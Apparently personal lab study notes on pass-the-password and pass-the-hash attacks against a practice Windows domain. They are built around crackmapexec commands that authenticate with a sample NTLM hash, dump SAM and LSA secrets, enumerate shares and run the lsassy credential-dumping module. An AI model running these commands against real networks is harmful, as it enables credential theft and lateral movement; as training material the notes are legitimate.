# Pass Attacks

Pass the Password/ Pass the hash

https://www.hackthebox.com/files/cheatsheet-using-crackmapexec.pdf

If we are able to crack a password or can dump the SAM hashes, we can leverage both for lateral movement in networks.

Anywhere we see Pwn3d with crackmapexec we are interest as it means we are local admin of those accounts.

![image.png](Pass%20Attacks/image.png)

We can also use Secretsdump to get the hashes of the users. 

```bash
crackmapexec --help #to see the attacks protocols that can be done
crackmapexec smb --help #to see the commands that can be use with SMB attack

1. Pass the password: 
crackmapexec smb 192.168.137.0/24 -u fcastle -d MARVEL.local -p Password1

2. Pass the hash:
crackmapexec smb 192.168.137.0/24 -u administrator -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f --local-auth

3. See the SAM (Security account manager) hashes
crackmapexec smb 192.168.137.0/24 -u administrator -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f --local-auth --sam

4. See the shares
crackmapexec smb 192.168.137.0/24 -u administrator -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f --local-auth --shares

crackmapexec smb 192.168.137.0/24 -u administrator -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f --local-auth --lsa

5. All the SMB modules that can be use
crackmapexec smb -L

6. Use modules
crackmapexec smb 192.168.137.0/24 -u administrator -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f --local-auth -M lsassy

7.Look on the data stored
cmedb
```

1.

![image.png](Pass%20Attacks/image%201.png)

2.

![image.png](Pass%20Attacks/image%202.png)

3.

![image.png](Pass%20Attacks/image%203.png)

4.

![image.png](Pass%20Attacks/image%204.png)

7.

![image.png](Pass%20Attacks/image%205.png)

![image.png](Pass%20Attacks/image%206.png)

# Mitigations

![image.png](Pass%20Attacks/image%207.png)